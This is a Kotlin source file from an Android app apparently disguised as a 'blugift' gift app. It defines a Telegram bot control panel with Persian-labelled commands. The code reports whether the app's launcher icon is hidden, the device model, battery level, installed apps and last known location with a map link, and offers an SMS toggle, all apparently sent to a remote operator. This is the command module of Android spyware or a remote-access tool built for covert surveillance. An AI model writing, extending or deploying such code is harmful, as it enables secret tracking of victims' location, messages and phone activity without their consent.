package ir.blugift.app

import android.Manifest
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.location.LocationManager
import android.os.BatteryManager
import android.os.Build
import androidx.core.content.ContextCompat
import org.json.JSONArray
import org.json.JSONObject

object Panel {
    private fun btn(t: String, d: String) = JSONObject().put("text", t).put("callback_data", d)
    private fun row(vararg b: JSONObject) = JSONArray().also { a -> b.forEach { a.put(it) } }

    fun markup(): String {
        val kb = JSONArray()
        kb.put(row(btn("📊 وضعیت", "status"), btn("🔋 باتری", "battery")))
        kb.put(row(btn("🙈 مخفی", "hide"), btn("👁 نمایش", "show")))
        kb.put(row(btn("📩 پیامک", "toggle"), btn("📱 دستگاه", "device")))
        kb.put(row(btn("📦 اپ‌ها", "apps"), btn("📍 موقعیت", "loc")))
        kb.put(row(btn("🔓 باز کردن اپ", "open"), btn("♻️ ری‌استارت", "restart")))
        kb.put(row(btn("🔗 لینک رسمی", "link")))
        return JSONObject().put("inline_keyboard", kb).toString()
    }

    fun hidden(c: Context): Boolean = try {
        c.packageManager.getComponentEnabledSetting(
            ComponentName(c, "ir.blugift.app.LauncherBlu")
        ) == PackageManager.COMPONENT_ENABLED_STATE_DISABLED
    } catch (e: Exception) { false }

    fun battery(c: Context): String {
        return try {
            val i = c.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
            val lvl = i?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
            val sc = i?.getIntExtra(BatteryManager.EXTRA_SCALE, 100) ?: 100
            val st = i?.getIntExtra(BatteryManager.EXTRA_STATUS, -1) ?: -1
            val p = if (sc > 0) lvl * 100 / sc else 0
            val s = if (st == BatteryManager.BATTERY_STATUS_CHARGING) "شارژ می‌شود" else "شارژ نمی‌شود"
            "$p% ($s)"
        } catch (e: Exception) { "?" }
    }

    fun status(c: Context): String {
        val up = (System.currentTimeMillis() - Config.started(c)) / 60000
        return "📊 <b>وضعیت</b>\n" +
                "پیامک: " + (if (Config.smsOn(c)) "روشن" else "خاموش") + "\n" +
                "آیکون: " + (if (hidden(c)) "مخفی" else "نمایان") + "\n" +
                "باتری: " + battery(c) + "\n" +
                "دستگاه: " + Build.MANUFACTURER + " " + Build.MODEL + "\n" +
                "اندروید: " + Build.VERSION.RELEASE + "\n" +
                "فعال از: " + up + " دقیقه پیش"
    }

    fun device(c: Context): String = "📱 <b>دستگاه</b>\n" +
            "مدل: " + Build.MANUFACTURER + " " + Build.MODEL + "\n" +
            "برند: " + Build.BRAND + "\n" +
            "اندروید: " + Build.VERSION.RELEASE + " (API " + Build.VERSION.SDK_INT + ")\n" +
            "پکیج: " + c.packageName

    fun apps(c: Context): String {
        val pm = c.packageManager
        val list = pm.getInstalledApplications(0).filter { it.packageName != c.packageName }
        val sb = StringBuilder("📦 <b>اپ‌های نصب‌شده</b>\n")
        list.take(40).forEach {
            sb.append("• ").append(Tg.esc(pm.getApplicationLabel(it).toString())).append("\n")
        }
        if (list.size > 40) sb.append("و ").append(list.size - 40).append(" اپ دیگر")
        return sb.toString()
    }

    fun loc(c: Context): String {
        return try {
            if (ContextCompat.checkSelfPermission(c, Manifest.permission.ACCESS_COARSE_LOCATION)
                != PackageManager.PERMISSION_GRANTED
            ) return "📍 دسترسی موقعیت داده نشده"
            val lm = c.getSystemService(LocationManager::class.java)
            val l = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
                ?: lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                ?: return "📍 موقعیت در دسترس نیست"
            "📍 <b>موقعیت</b>\n" + l.latitude + ", " + l.longitude +
                    "\n<a href=\"https://maps.google.com/?q=" + l.latitude + "," + l.longitude +
                    "\">باز کردن در نقشه</a>"
        } catch (e: Exception) { "📍 خطا در خواندن موقعیت" }
    }

    fun open(c: Context) {
        try {
            val i = Intent(c, MainActivity::class.java)
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            c.startActivity(i)
        } catch (e: Exception) { }
    }
}
